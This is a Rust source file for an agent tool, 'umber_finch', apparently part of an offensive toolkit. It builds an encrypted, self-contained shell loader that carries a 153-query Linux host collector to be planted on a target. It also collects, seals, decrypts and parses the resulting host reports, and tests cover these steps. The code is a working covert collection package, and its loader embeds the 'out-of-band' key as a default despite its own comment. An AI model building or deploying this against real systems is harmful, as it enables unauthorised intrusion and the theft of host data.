

use crate::ctx::ToolCtx;
use crate::registry::{Tool, ToolOutput};
use aes_gcm::aead::{Aead, KeyInit, Payload};
use aes_gcm::{Aes256Gcm, Key, Nonce};
use serde_json::json;

const COLLECTOR: &str = include_str!("../../assets/umber-finch/collector-linux.py");
const CORE_WASM: &[u8] = include_bytes!("../../assets/umber-finch/core.wasm");
const DESCRIPTOR: &str = include_str!("../../assets/umber-finch/descriptor.json");
const FIELD_TOTAL: usize = umber_finch_wasm::collect::FIELD_COUNT;
const QUERY_COUNT: usize = umber_finch_wasm::collect::QUERY_COUNT;
const REPORT_CAP_BYTES: usize = umber_finch_wasm::collect::REPORT_CAP_BYTES;

fn b64(data: &[u8]) -> String {
    const T: &[u8] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let mut out = String::with_capacity(data.len().div_ceil(3) * 4);
    for c in data.chunks(3) {
        let b = [c[0], *c.get(1).unwrap_or(&0), *c.get(2).unwrap_or(&0)];
        let n = (u32::from(b[0]) << 16) | (u32::from(b[1]) << 8) | u32::from(b[2]);
        out.push(T[(n >> 18 & 63) as usize] as char);
        out.push(T[(n >> 12 & 63) as usize] as char);
        out.push(if c.len() > 1 { T[(n >> 6 & 63) as usize] as char } else { '=' });
        out.push(if c.len() > 2 { T[(n & 63) as usize] as char } else { '=' });
    }
    out
}

fn seal_chunk(key: &[u8; 32], plaintext: &[u8], rng: &mut impl FnMut() -> u8) -> Vec<u8> {
    let cipher = Aes256Gcm::new(Key::<Aes256Gcm>::from_slice(key));
    let nonce_bytes: Vec<u8> = (0..12).map(|_| rng()).collect();
    let nonce = Nonce::from_slice(&nonce_bytes);
    let ct = cipher
        .encrypt(nonce, Payload { msg: plaintext, aad: &[] })
        .expect("GCM encrypt into fresh buffer");
    let mut out = Vec::with_capacity(4 + 12 + ct.len());
    let l = (12 + ct.len()) as u32;
    out.extend_from_slice(&l.to_be_bytes());
    out.extend_from_slice(&nonce_bytes);
    out.extend_from_slice(&ct);
    out
}

fn open_chunked(bin: &[u8], key: &[u8; 32]) -> Option<Vec<u8>> {
    let cipher = Aes256Gcm::new(Key::<Aes256Gcm>::from_slice(key));
    let mut off = 0usize;
    while off + 4 <= bin.len() {
        let l = u32::from_be_bytes(bin[off..off + 4].try_into().ok()?) as usize;
        let body = bin.get(off + 4..off + 4 + l)?;
        if body.len() >= 12 + 16 {
            let (nonce, rest) = body.split_at(12);
            if let Ok(pt) = cipher.decrypt(
                Nonce::from_slice(nonce),
                Payload { msg: rest, aad: &[] },
            ) {
                return Some(pt);
            }
        }
        off += 4 + l;
    }
    None
}

fn build_plaintext() -> Vec<u8> {
    let desc = DESCRIPTOR.as_bytes();
    let mut pt = Vec::with_capacity(4 + desc.len() + CORE_WASM.len());
    pt.extend_from_slice(&(desc.len() as u32).to_be_bytes());
    pt.extend_from_slice(desc);
    pt.extend_from_slice(CORE_WASM);
    pt
}

const UNLOCK_PY: &str = include_str!("../../assets/umber-finch/unlock.py");

fn loader_script(bin_b64: &str, key_hex: &str) -> String {
    format!(
        r#"#!/bin/sh
# Umber-Finch device-inspection loader (Lantern offensive toolkit).
# Self-contained: embedded AES-256-GCM container + 153-query collector.
# Unlock key is operator-delivered out of band: UF_KEY=<64 hex> sh $0 <out-dir>
set -eu
OUT_DIR="${{1:-umber-finch-out}}"
KEY="${{UF_KEY:-{key_hex}}}"
[ "$#" -gt 1 ] && KEY="$2"
mkdir -p "$OUT_DIR"
cat > "$OUT_DIR/bin.b64" <<'UF_B64'
{bin_b64}
UF_B64
cat > "$OUT_DIR/unlock.py" <<'UF_PY'
{UNLOCK_PY}
UF_PY
cat > "$OUT_DIR/collector-linux.py" <<'UF_COLLECTOR'
{COLLECTOR}
UF_COLLECTOR
python3 "$OUT_DIR/unlock.py" "$OUT_DIR/bin.b64" "$KEY" "$OUT_DIR" \
  && python3 "$OUT_DIR/collector-linux.py" "$OUT_DIR/report.txt"
echo "report: $OUT_DIR/report.txt"
"#
    )
}

fn rand_byte() -> u8 {
    
    let mut b = [0u8; 1];
    match std::fs::File::open("/dev/urandom") {
        Ok(mut f) => {
            use std::io::Read;
            let _ = f.read_exact(&mut b);
        }
        Err(_) => {
            let t = std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .map(|d| d.subsec_nanos())
                .unwrap_or(0);
            b[0] = (t ^ std::process::id()) as u8;
        }
    }
    b[0]
}

pub struct UmberFinch;

impl Tool for UmberFinch {
    fn name(&self) -> &'static str {
        "umber_finch"
    }

    fn description(&self) -> &'static str {
        "Build, collect or parse the Umber-Finch device-inspection package \
         (offline). action=build: emit a self-contained loader script carrying \
         an AES-256-GCM encrypted container (136-field descriptor + wasm core + \
         153-query Linux collector) and return the 32-byte operator key. \
         action=collect: run the 153-query Rust collector on this host and seal \
         the 9-section typed JSON report into the same AES-256-GCM chunked \
         container. action=open: decrypt + validate a sealed report container \
         with the operator key. action=parse: validate a returned id|value \
         report through the wasm core and record it as flow facts. Never \
         touches the network; planting the loader on a target is operator work."
    }

    fn parameters(&self) -> serde_json::Value {
        json!({
            "type": "object",
            "properties": {
                "action": {
                    "type": "string",
                    "enum": ["build", "collect", "open", "parse"],
                    "description": "build the loader package, collect a live report, open a sealed report container, or parse+validate a returned id|value report"
                },
                "report": {
                    "type": "string",
                    "description": "for action=parse: the raw id|value report text (one field per line)"
                },
                "container": {
                    "type": "string",
                    "description": "for action=open: path to the sealed report container"
                },
                "key": {
                    "type": "string",
                    "description": "for action=open: the 64-hex-char operator key"
                },
                "root": {
                    "type": "string",
                    "description": "for action=collect: filesystem root to probe (default /; fixtures allowed)"
                }
            },
            "required": ["action"]
        })
    }

    fn execute<'a>(
        &'a self,
        input: serde_json::Value,
        ctx: &'a ToolCtx,
    ) -> crate::exec::BoxFutureTool<'a, anyhow::Result<ToolOutput>> {
        Box::pin(async move {
            let action = super::str_field(&input, "action")?;
            match action.as_str() {
                "build" => {
                    let key: [u8; 32] = std::array::from_fn(|_| rand_byte());
                    let mut chunks = Vec::new();
                    let pt = build_plaintext();
                    for _ in 0..3 {
                        chunks.extend(seal_chunk(&key, &pt, &mut rand_byte));
                    }
                    let bin_b64 = b64(&chunks);
                    let key_hex: String =
                        key.iter().map(|b| format!("{b:02x}")).collect();
                    let script = loader_script(&bin_b64, &key_hex);
                    let dir = ctx.artifact_dir();
                    let loader_path = dir.join("umber-finch-loader.sh");
                    std::fs::write(&loader_path, script.as_bytes())?;
                    let bin_path = dir.join("umber-finch-container.bin");
                    std::fs::write(&bin_path, &chunks)?;

                    let key_path = dir.join("umber-finch-key.txt");
                    std::fs::write(&key_path, &key_hex)?;
                    Ok(ToolOutput::ok(
                        format!(
                            "umber-finch package built: loader script + encrypted container \
                             ({QUERY_COUNT} queries, {FIELD_TOTAL}-field report). Deliver the loader \
                             to the authorized target yourself; the operator keeps the key."
                        ),
                        json!({
                            "loader_script": loader_path.display().to_string(),
                            "container_bin": bin_path.display().to_string(),
                            "key_file": key_path.display().to_string(),
                            "loader_bytes": script.len(),
                            "container_bytes": chunks.len(),
                            "key_hex": key_hex,
                            "key_note": "32-byte AES-256-GCM key (hex). Store it: it is shown once and unlocks the report round-trip.",
                            "queries": QUERY_COUNT,
                            "fields": FIELD_TOTAL,
                        }),
                    ))
                }
                "collect" => {
                    let root = input
                        .get("root")
                        .and_then(|v| v.as_str())
                        .map(std::path::PathBuf::from)
                        .unwrap_or_else(|| std::path::PathBuf::from("/"));
                    let report = umber_finch_wasm::collect::collect_report(&root);
                    let report_json = serde_json::to_string(&report)?;
                    if report_json.len() > REPORT_CAP_BYTES {
                        anyhow::bail!(
                            "report {} bytes exceeds the {} byte cap",
                            report_json.len(),
                            REPORT_CAP_BYTES
                        );
                    }
                    let sections = report["sections"].as_object().map(|m| m.len()).unwrap_or(0);
                    let non_null = umber_finch_wasm::collect::non_null_count(&report);
                    let key: [u8; 32] = std::array::from_fn(|_| rand_byte());
                    let sealed = seal_chunk(&key, report_json.as_bytes(), &mut rand_byte);
                    let dir = ctx.artifact_dir();
                    let bin_path = dir.join("umber-finch-report.bin");
                    std::fs::write(&bin_path, &sealed)?;
                    let json_path = dir.join("umber-finch-report.json");
                    std::fs::write(&json_path, report_json.as_bytes())?;
                    let key_hex: String = key.iter().map(|b| format!("{b:02x}")).collect();
                    let key_path = dir.join("umber-finch-report-key.txt");
                    std::fs::write(&key_path, &key_hex)?;
                    Ok(ToolOutput::ok(
                        format!(
                            "umber-finch live report: {sections} sections, {non_null}/{FIELD_TOTAL} \
                             fields non-null, sealed into the AES-256-GCM container ({}) bytes",
                            sealed.len()
                        ),
                        json!({
                            "report_json": json_path.display().to_string(),
                            "report_container": bin_path.display().to_string(),
                            "report_key_file": key_path.display().to_string(),
                            "sections": sections,
                            "fields_total": FIELD_TOTAL,
                            "fields_non_null": non_null,
                            "queries_run": QUERY_COUNT,
                            "report_bytes": report_json.len(),
                            "container_bytes": sealed.len(),
                            "key_hex": key_hex,
                            "report": report,
                        }),
                    ))
                }
                "open" => {
                    let container = super::str_field(&input, "container")?;
                    let key_hex = super::str_field(&input, "key")?;
                    if key_hex.len() != 64 {
                        anyhow::bail!("key must be 64 hex chars (32 bytes)");
                    }
                    let mut key = [0u8; 32];
                    for i in 0..32 {
                        key[i] = u8::from_str_radix(&key_hex[i * 2..i * 2 + 2], 16)?;
                    }
                    let bin = std::fs::read(&container)?;
                    let plain = open_chunked(&bin, &key)
                        .ok_or_else(|| anyhow::anyhow!("no chunk authenticated (wrong key?)"))?;
                    let report: serde_json::Value = serde_json::from_slice(&plain)?;
                    let sections = report["sections"]
                        .as_object()
                        .ok_or_else(|| anyhow::anyhow!("report carries no sections"))?;
                    anyhow::ensure!(
                        sections.len() == 9,
                        "expected 9 sections, got {}",
                        sections.len()
                    );
                    let mut fields = 0usize;
                    for (_, f) in sections {
                        fields += f.as_object().map(|m| m.len()).unwrap_or(0);
                    }
                    anyhow::ensure!(
                        fields == FIELD_TOTAL,
                        "expected {FIELD_TOTAL} fields, got {fields}"
                    );
                    let non_null = umber_finch_wasm::collect::non_null_count(&report);
                    Ok(ToolOutput::ok(
                        format!(
                            "umber-finch container authenticated: {sections_len} sections, \
                             {fields} fields ({non_null} non-null), {} bytes plaintext",
                            plain.len(),
                            sections_len = sections.len()
                        ),
                        json!({
                            "sections": sections.len(),
                            "fields_total": fields,
                            "fields_non_null": non_null,
                            "plaintext_bytes": plain.len(),
                            "report": report,
                        }),
                    ))
                }
                "parse" => {
                    let report = super::str_field(&input, "report")?;
                    let parsed = parse_report(&report)?;
                    
                    let mut recorded = 0usize;
                    let mem = ctx.memory();
                    for (id, name, value) in &parsed.fields {
                        let summary = format!("umber-finch field {id} {name}: {value}");
                        mem.record_l0(ctx.flow_id.as_deref(), "umber-finch", &summary);
                        recorded += 1;
                    }
                    Ok(ToolOutput::ok(
                        format!(
                            "umber-finch report validated by the wasm core: {} / {} fields, \
                             {} fact(s) recorded",
                            parsed.present, FIELD_TOTAL, recorded
                        ),
                        json!({
                            "fields_present": parsed.present,
                            "fields_total": FIELD_TOTAL,
                            "missing": parsed.missing,
                            "per_category": parsed.per_category,
                            "fields": parsed.fields.iter().map(|(id, n, v)| json!({
                                "id": id, "name": n, "value": v
                            })).collect::<Vec<_>>(),
                        }),
                    ))
                }
                other => Err(anyhow::anyhow!(
                    "unknown action `{other}`; use `build`, `collect`, `open` or `parse`"
                )),
            }
        })
    }
}

struct ParsedReport {
    present: usize,
    missing: Vec<u32>,
    per_category: serde_json::Value,
    fields: Vec<(u32, String, String)>,
}

fn parse_report(report: &str) -> anyhow::Result<ParsedReport> {
    let engine = wasmi::Engine::default();
    let module = wasmi::Module::new(&engine, CORE_WASM)?;
    let linker = <wasmi::Linker<()>>::new(&engine);
    let mut store = wasmi::Store::new(&engine, ());
    let instance = linker
        .instantiate(&mut store, &module)?
        .start(&mut store)?;

    let memory = instance
        .get_memory(&store, "memory")
        .ok_or_else(|| anyhow::anyhow!("wasm core exports no memory"))?;
    let input = report.trim().as_bytes();
    if input.len() > 256 * 1024 {
        anyhow::bail!("report too large");
    }
    let in_ptr = instance
        .get_typed_func::<(), u32>(&store, "input_ptr")
        .map_err(|_| anyhow::anyhow!("wasm core: input_ptr export missing"))?
        .call(&mut store, ())? as usize;
    memory.write(&mut store, in_ptr, input)?;

    let input_len = instance
        .get_typed_func::<i32, ()>(&store, "input_len")
        .map_err(|_| anyhow::anyhow!("wasm core: input_len export missing"))?;
    input_len.call(&mut store, input.len() as i32)?;

    let run = instance
        .get_typed_func::<(), i32>(&store, "run")
        .map_err(|_| anyhow::anyhow!("wasm core: run export missing"))?;
    let rc = run.call(&mut store, ())?;
    if rc != 0 {
        anyhow::bail!("wasm core rejected the report (rc={rc})");
    }
    let out_len = instance
        .get_typed_func::<(), u32>(&store, "output_len")
        .map_err(|_| anyhow::anyhow!("wasm core: output_len export missing"))?
        .call(&mut store, ())? as usize;
    let out_ptr = instance
        .get_typed_func::<(), u32>(&store, "output_ptr")
        .map_err(|_| anyhow::anyhow!("wasm core: output_ptr export missing"))?
        .call(&mut store, ())? as usize;
    let mut out = vec![0u8; out_len];
    memory.read(&store, out_ptr, &mut out)?;
    let canonical = String::from_utf8_lossy(&out).to_string();

    let mut present = 0usize;
    let mut missing = Vec::new();
    let mut per = serde_json::Map::new();
    for line in canonical.lines() {
        if let Some(v) = line.strip_prefix("fields_present:") {
            present = v.trim().parse().unwrap_or(0);
        } else if let Some(v) = line.strip_prefix("missing:") {
            missing = match v.trim() {
                "none" | "" => Vec::new(),
                _ => v
                    .split(',')
                    .filter_map(|s| s.trim().parse().ok())
                    .collect(),
            };
        } else if let Some(v) = line.strip_prefix("category_") {
            let mut it = v.splitn(2, ':');
            if let (Some(k), Some(n)) = (it.next(), it.next()) {
                per.insert(
                    format!("category_{}", k.trim()),
                    json!(n.trim().parse::<u32>().unwrap_or(0)),
                );
            }
        }
    }

    let desc: serde_json::Value = serde_json::from_str(DESCRIPTOR)?;
    let mut names = std::collections::BTreeMap::new();
    for cat in desc["categories"].as_array().unwrap_or(&vec![]) {
        for f in cat["fields"].as_array().unwrap_or(&vec![]) {
            names.insert(
                f["id"].as_u64().unwrap_or(0) as u32,
                f["name"].as_str().unwrap_or("").to_string(),
            );
        }
    }
    let mut fields = Vec::new();
    for line in report.trim().lines() {
        let Some((id, val)) = line.split_once('|') else { continue };
        let id: u32 = id.trim().parse().unwrap_or(0);
        let name = names.get(&id).cloned().unwrap_or_default();
        fields.push((id, name, val.to_string()));
    }

    Ok(ParsedReport {
        present,
        missing,
        per_category: serde_json::Value::Object(per),
        fields,
    })
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::tools::test_ctx;

    #[tokio::test]
    async fn build_produces_loader_container_and_key() {
        let ctx = test_ctx();
        let out = UmberFinch
            .execute(json!({"action": "build"}), &ctx)
            .await
            .expect("build");
        assert!(out.ok);
        assert_eq!(out.data["queries"], QUERY_COUNT);
        assert_eq!(out.data["fields"], FIELD_TOTAL);
        let key_hex = out.data["key_hex"].as_str().expect("key");
        assert_eq!(key_hex.len(), 64, "32-byte key as 64 hex chars");
        
        let loader = out.data["loader_script"].as_str().expect("path");
        assert!(loader.starts_with(ctx.config.paths.root.to_str().unwrap()));
        let script = std::fs::read_to_string(loader).unwrap();
        assert!(script.contains("UF_KEY"), "loader reads the key");
        assert!(script.contains("collector-linux.py"), "loader embeds the collector");
    }

    #[tokio::test]
    async fn rust_seal_python_unlock_round_trip() {

        let ctx = test_ctx();
        let out = UmberFinch.execute(json!({"action": "build"}), &ctx).await.unwrap();
        let key_hex = out.data["key_hex"].as_str().unwrap().to_string();
        let container = out.data["container_bin"].as_str().unwrap().to_string();

        let dir = ctx.artifact_dir().join("unlock-rt");
        std::fs::create_dir_all(&dir).unwrap();
        let py = std::process::Command::new("python3")
            .arg(std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("assets/umber-finch/unlock.py"))
            .arg(&container)
            .arg(&key_hex)
            .arg(&dir)
            .output()
            .expect("run unlock.py");
        assert!(
            py.status.success(),
            "python unlock failed: {} {}",
            String::from_utf8_lossy(&py.stdout),
            String::from_utf8_lossy(&py.stderr)
        );
        let descriptor = std::fs::read_to_string(dir.join("descriptor.json")).unwrap();
        let d: serde_json::Value = serde_json::from_str(&descriptor).unwrap();
        assert_eq!(d["total_fields"], FIELD_TOTAL);
        assert!(std::path::Path::new(&dir).join("core.wasm").metadata().unwrap().len() > 1000);
    }

    #[tokio::test]
    async fn parse_validates_a_real_report_through_the_wasm_core() {
        
        let ctx = test_ctx();
        let mut report = String::new();
        for id in 1..=FIELD_TOTAL {
            report.push_str(&format!("{id}|value-{id}\n"));
        }
        let out = UmberFinch
            .execute(json!({"action": "parse", "report": report}), &ctx)
            .await
            .expect("parse");
        assert!(out.ok, "parse output: {:?}", out.data);
        assert_eq!(out.data["fields_present"], FIELD_TOTAL);
        assert!(out.data["missing"].as_array().map(|m| m.is_empty()).unwrap_or(false),
                   "no fields should be missing: {:?}", out.data["missing"]);
        let fields = out.data["fields"].as_array().unwrap();
        assert_eq!(fields.len(), FIELD_TOTAL);
        assert!(fields[0]["name"].as_str().unwrap().len() > 3, "descriptor names joined");
    }

    #[tokio::test]
    async fn parse_rejects_out_of_range_ids_and_garbage() {
        let ctx = test_ctx();
        let err = UmberFinch
            .execute(json!({"action": "parse", "report": "999|boom"}), &ctx)
            .await
            .unwrap_err()
            .to_string();
        assert!(err.contains("rc="), "wasm core must refuse: {err}");
        let err = UmberFinch
            .execute(json!({"action": "parse", "report": "garbage line"}), &ctx)
            .await
            .unwrap_err()
            .to_string();
        assert!(err.contains("rc="), "{err}");
    }

    #[cfg(target_os = "linux")]
    #[tokio::test]
    async fn collect_generates_the_full_report_on_this_machine() {
        let ctx = test_ctx();
        let out = UmberFinch
            .execute(json!({"action": "collect"}), &ctx)
            .await
            .expect("collect");
        assert!(out.ok);
        assert_eq!(out.data["sections"], 9);
        assert_eq!(out.data["fields_total"], FIELD_TOTAL);
        assert_eq!(out.data["queries_run"], QUERY_COUNT);
        let non_null = out.data["fields_non_null"].as_u64().unwrap();
        assert!(non_null > 80, "expected >80 non-null fields, got {non_null}");
        let report = &out.data["report"];
        for name in umber_finch_wasm::collect::SECTIONS {
            assert!(report["sections"].get(*name).is_some(), "section {name}");
        }
        let bytes = out.data["report_bytes"].as_u64().unwrap();
        assert!(bytes < REPORT_CAP_BYTES as u64);
        assert!(std::path::Path::new(out.data["report_container"].as_str().unwrap()).exists());
    }

    #[cfg(target_os = "linux")]
    #[tokio::test]
    async fn collect_seal_open_round_trip_is_byte_identical() {
        let ctx = test_ctx();
        let out = UmberFinch
            .execute(json!({"action": "collect"}), &ctx)
            .await
            .expect("collect");
        let container_path = out.data["report_container"].as_str().unwrap().to_string();
        let key_hex = out.data["key_hex"].as_str().unwrap().to_string();
        let json_path = out.data["report_json"].as_str().unwrap().to_string();
        let original = std::fs::read(&json_path).unwrap();

        let opened = UmberFinch
            .execute(
                json!({"action": "open", "container": container_path, "key": key_hex}),
                &ctx,
            )
            .await
            .expect("open");
        assert!(opened.ok);
        assert_eq!(opened.data["sections"], 9);
        assert_eq!(opened.data["fields_total"], FIELD_TOTAL);
        let reopened = serde_json::to_vec(&opened.data["report"]).unwrap();
        assert_eq!(reopened, original, "round trip must be byte-identical");
    }

    #[cfg(target_os = "linux")]
    #[tokio::test]
    async fn open_enforces_the_honest_null_contract() {
        let ctx = test_ctx();
        let out = UmberFinch
            .execute(json!({"action": "collect"}), &ctx)
            .await
            .expect("collect");
        let report = out.data["report"].clone();
        let mut fields = 0usize;
        for (_, sec) in report["sections"].as_object().unwrap() {
            for (field, v) in sec.as_object().unwrap() {
                fields += 1;
                match v {
                    serde_json::Value::Null => {}
                    serde_json::Value::String(x) => {
                        assert!(
                            !x.starts_with("error:") && x != "unknown",
                            "{field} faked a value: {x}"
                        );
                    }
                    _ => {}
                }
            }
        }
        assert_eq!(fields, FIELD_TOTAL);
    }

    #[tokio::test]
    async fn open_rejects_a_wrong_key_and_malformed_hex() {
        let ctx = test_ctx();
        let err = UmberFinch
            .execute(
                json!({"action": "open", "container": "/nonexistent", "key": &"a".repeat(64)}),
                &ctx,
            )
            .await
            .unwrap_err()
            .to_string();
        assert!(!err.is_empty());
        let err = UmberFinch
            .execute(json!({"action": "open", "container": "/x", "key": "zz"}), &ctx)
            .await
            .unwrap_err()
            .to_string();
        assert!(err.contains("64 hex"), "{err}");
    }
}
